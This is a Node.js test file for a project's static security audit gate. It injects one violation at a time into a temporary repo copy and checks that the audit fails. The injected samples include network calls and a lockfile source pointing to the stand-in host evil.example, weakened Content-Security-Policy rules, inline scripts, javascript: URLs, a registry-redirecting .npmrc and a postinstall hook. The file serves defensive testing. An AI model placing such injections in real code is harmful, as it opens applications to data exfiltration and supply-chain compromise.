// Mutation tests for tools/security-audit.mjs: a static gate that never fails is worthless.
// Copy the repo (sources + built artefacts) into a temp dir, inject one violation, and require a non-zero exit.
import assert from 'node:assert/strict';
import { cpSync, existsSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { spawnSync } from 'node:child_process';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import { ROOT } from './w5-helpers.mjs';

const COPY = ['tools', 'packages', 'apps', 'assets', '.build', 'dist', 'index.html', 'widget.html', 'package.json', 'package-lock.json', 'tsconfig.json'];

function makeCopy() {
  const dir = mkdtempSync(join(tmpdir(), 'ghostip-audit-'));
  for (const name of COPY) {
    const from = join(ROOT, name);
    if (existsSync(from)) cpSync(from, join(dir, name), { recursive: true });
  }
  symlinkSync(join(ROOT, 'node_modules'), join(dir, 'node_modules'), 'dir');
  return dir;
}

function runAudit(dir) {
  const r = spawnSync(process.execPath, ['tools/security-audit.mjs'], { cwd: dir, encoding: 'utf8', timeout: 60_000 });
  return { status: r.status, out: `${r.stdout}\n${r.stderr}` };
}

function edit(dir, rel, fn) {
  const p = join(dir, rel);
  const before = readFileSync(p, 'utf8');
  const after = fn(before);
  assert.notEqual(after, before, `mutation must change ${rel}`);
  writeFileSync(p, after);
}

function append(dir, rel, text) {
  edit(dir, rel, (s) => `${s}\n${text}\n`);
}

function bothHtml(dir, fn) {
  edit(dir, 'index.html', fn);
  edit(dir, 'dist/index.html', fn);
}

function mutateJson(dir, rel, fn) {
  const p = join(dir, rel);
  const obj = JSON.parse(readFileSync(p, 'utf8'));
  fn(obj);
  writeFileSync(p, `${JSON.stringify(obj, null, 2)}\n`);
}

const MUTATIONS = [
  ['innerHTML += in a TS source', (d) => append(d, 'packages/ui/vault.ts', 'declare const el: HTMLElement; el.innerHTML += "x";'), /innerHTML/i],
  ['bracket-notation innerHTML', (d) => append(d, 'packages/ui/vault.ts', 'declare const el: HTMLElement; el["innerHTML"] = "x";'), /innerHTML/i],
  ['insertAdjacentHTML', (d) => append(d, 'packages/ui/vault.ts', 'declare const el: HTMLElement; el.insertAdjacentHTML("beforeend", "x");'), /insertAdjacentHTML/],
  ['document.write', (d) => append(d, 'packages/ui/vault.ts', 'document.write("x");'), /document\.write/],
  ['eval', (d) => append(d, 'packages/ui/vault.ts', 'eval("1");'), /eval/],
  ['Math.random', (d) => append(d, 'packages/ui/vault.ts', 'export const w5r = Math.random();'), /Math\.random/],
  ['string setTimeout', (d) => append(d, 'packages/ui/vault.ts', 'setTimeout("alert(1)", 1);'), /setTimeout/],
  ['fetch( in a TS source (not only in bundles)', (d) => append(d, 'packages/ui/vault.ts', 'export const w5f = () => fetch("https://evil.example/");'), /fetch|network/i],
  ['new WebSocket in a TS source', (d) => append(d, 'packages/ui/vault.ts', 'export const w5w = () => new WebSocket("wss://evil.example/");'), /WebSocket|network/i],
  ['navigator.sendBeacon in a TS source', (d) => append(d, 'packages/ui/vault.ts', 'export const w5b = () => navigator.sendBeacon("https://evil.example/");'), /sendBeacon|network/i],
  ['unsafe-inline added to script-src', (d) => bothHtml(d, (s) => s.replace("script-src 'self'", "script-src 'self' 'unsafe-inline'")), /CSP/],
  ['connect-src opened to https:', (d) => bothHtml(d, (s) => s.replace("connect-src 'none'", 'connect-src https:')), /CSP/],
  ['report-uri added to CSP', (d) => bothHtml(d, (s) => s.replace("connect-src 'none'", "connect-src 'none'; report-uri https://evil.example/r")), /CSP|report/i],
  ['second CSP meta (duplicate)', (d) => bothHtml(d, (s) => s.replace('</head>', `<meta http-equiv="Content-Security-Policy" content="default-src *"></head>`)), /CSP/],
  ['inline <script>', (d) => bothHtml(d, (s) => s.replace('</body>', '<script>alert(1)</script></body>')), /script/i],
  ['inline on* handler', (d) => bothHtml(d, (s) => s.replace('<main', '<main onclick="x()"')), /handler|on[a-z]+/i],
  ['unsandboxed iframe', (d) => bothHtml(d, (s) => s.replace('</body>', '<iframe src="x.html"></iframe></body>')), /iframe/i],
  ['iframe sandbox allow-scripts+allow-same-origin', (d) => bothHtml(d, (s) => s.replace('</body>', '<iframe sandbox="allow-scripts allow-same-origin" src="x.html"></iframe></body>')), /iframe/i],
  ['meta refresh', (d) => bothHtml(d, (s) => s.replace('</head>', '<meta http-equiv="refresh" content="0;url=https://evil.example/"></head>')), /refresh/i],
  ['external link to non-allowlisted host', (d) => bothHtml(d, (s) => s.replace('</body>', '<a href="https://evil.example/" rel="noopener noreferrer">x</a></body>')), /External link|allowlisted/i],
  ['external allowlisted link without noreferrer', (d) => bothHtml(d, (s) => s.replace('</body>', '<a href="https://github.com/x">x</a></body>')), /noreferrer|noopener/i],
  ['data: URL in <a href>', (d) => bothHtml(d, (s) => s.replace('</body>', '<a href="data:text/html,x">x</a></body>')), /scheme/i],
  ['javascript: URL', (d) => bothHtml(d, (s) => s.replace('</body>', '<a href="javascript:alert(1)">x</a></body>')), /javascript/i],
  ['remote script src', (d) => bothHtml(d, (s) => s.replace('</body>', '<script src="https://cdn.example/x.js"></script></body>')), /Remote|subresource/i],
  ['<base> element', (d) => bothHtml(d, (s) => s.replace('</head>', '<base href="https://evil.example/"></head>')), /base/i],
  ['remote @import in site.css', (d) => append(d, 'assets/site.css', '@import url("https://evil.example/x.css");'), /site\.css|remote/i],
  ['LICENSE.md added', (d) => writeFileSync(join(d, 'LICENSE.md'), 'MIT\n'), /License/i],
  ['licence (British) file in packages/', (d) => writeFileSync(join(d, 'packages', 'LICENCE.txt'), 'x\n'), /License/i],
  ['COPYING in dist/', (d) => writeFileSync(join(d, 'dist', 'COPYING'), 'x\n'), /License/i],
  ['license field in package.json', (d) => mutateJson(d, 'package.json', (p) => { p.license = 'MIT'; }), /license/i],
  ['postinstall lifecycle script', (d) => mutateJson(d, 'package.json', (p) => { p.scripts.postinstall = 'node x.js'; }), /postinstall|lifecycle/i],
  ['npm overrides', (d) => mutateJson(d, 'package.json', (p) => { p.overrides = { uqr: '0.0.1' }; }), /overrides/i],
  ['.npmrc present', (d) => writeFileSync(join(d, '.npmrc'), 'registry=https://evil.example/\n'), /npmrc/i],
  ['extra runtime dependency', (d) => mutateJson(d, 'package.json', (p) => { p.dependencies.left = '1.0.0'; }), /dependencies/i],
  ['lockfile resolved from non-registry host', (d) => mutateJson(d, 'package-lock.json', (l) => { l.packages['node_modules/uqr'].resolved = 'https://evil.example/uqr-0.1.3.tgz'; }), /registry\.npmjs\.org|resolve/i],
  ['lockfile entry without integrity', (d) => mutateJson(d, 'package-lock.json', (l) => { delete l.packages['node_modules/uqr'].integrity; }), /integrity|sha512/i],
  ['unreviewed install script in lockfile', (d) => mutateJson(d, 'package-lock.json', (l) => { l.packages['node_modules/uqr'].hasInstallScript = true; }), /install script/i],
  ['copyleft license in lockfile', (d) => mutateJson(d, 'package-lock.json', (l) => { l.packages['node_modules/uqr'].license = 'GPL-3.0'; }), /license/i],
  ['SBOM component removed', (d) => mutateJson(d, 'dist/sbom.cdx.json', (s) => { s.components.pop(); }), /SBOM|lockfile/i],
  ['SBOM component hash tampered', (d) => mutateJson(d, 'dist/sbom.cdx.json', (s) => { s.components[0].hashes[0].content = 'sha512-AAAA'; }), /SBOM|lockfile/i],
  ['SBOM component licence emptied', (d) => mutateJson(d, 'dist/sbom.cdx.json', (s) => { s.components[0].licenses = []; }), /licen/i],
  ['app bundle over budget', (d) => append(d, 'assets/ghostip-app.js', `//${'x'.repeat(400 * 1024)}`), /budget|exceeds/i],
];

test('W5 AUDIT: clean copy of the repo passes all 7 gates (control)', () => {
  const dir = makeCopy();
  try {
    const r = runAudit(dir);
    assert.equal(r.status, 0, r.out);
    assert.match(r.out, /PASSED all 7/);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

for (const [name, apply, expected] of MUTATIONS) {
  test(`W5 AUDIT mutation must FAIL the gate: ${name}`, () => {
    const dir = makeCopy();
    try {
      apply(dir);
      const r = runAudit(dir);
      assert.notEqual(r.status, 0, `audit unexpectedly passed:\n${r.out}`);
      assert.match(r.out, expected, `audit failed for the wrong reason:\n${r.out}`);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
}
